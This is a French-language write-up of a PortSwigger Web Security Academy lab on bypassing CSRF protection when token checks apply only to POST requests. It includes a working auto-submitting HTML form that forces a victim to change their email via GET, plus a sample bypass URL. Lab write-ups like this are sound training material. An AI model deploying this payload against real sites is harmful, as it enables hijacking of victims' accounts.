---
icon: repeat
---

# CSRF avec validation du jeton selon la méthode HTTP

### CSRF where token validation depends on request method

{% embed url="https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-validation-depends-on-request-method" %}

#### Contexte du lab

La fonctionnalité de changement d’email est vulnérable à une attaque CSRF. Une défense est présente, mais elle n’est appliquée qu’à certains types de requêtes. Objectif : héberger une page sur le serveur d’exploit qui force la victime à changer son adresse email.\
Identifiants fournis pour tests : `wiener:peter`.

#### Constat

* Un jeton CSRF est vérifié pour les requêtes **POST**.

<figure><img src="../../.gitbook/assets/{7AC1E905-8E8F-4586-AD8A-5B5456F76E93}.png" alt=""><figcaption></figcaption></figure>

* La même action acceptée en **GET** **n’exige pas** de jeton.
* L’endpoint concerné : `/my-account/change-email`.

<figure><img src="../../.gitbook/assets/{209AEB89-40CF-4130-A44B-5C24F83AD2DE}.png" alt=""><figcaption></figcaption></figure>

Héberger sur le serveur d’exploit une page qui envoie automatiquement une requête **GET** vers l’endpoint de changement d’email :

```html
<form class="login-form" name="change-email-form" action="https://0a72007c0337ccb880ed1c9b00fa00d1.web-security-academy.net/my-account/change-email" method="GET">
           <input required="" type="email" name="email" value="Hacked@byjordan.com">
</form>

<script>
   document.forms[0].submit();
</script>
```

L’URL suivante illustre le contournement (aucun jeton requis en GET)

```html
/my-account/change-email?email=test%40test.com
```

<figure><img src="../../.gitbook/assets/{C0479810-BBD1-4F65-B125-66A8FB36BD82}.png" alt=""><figcaption></figcaption></figure>
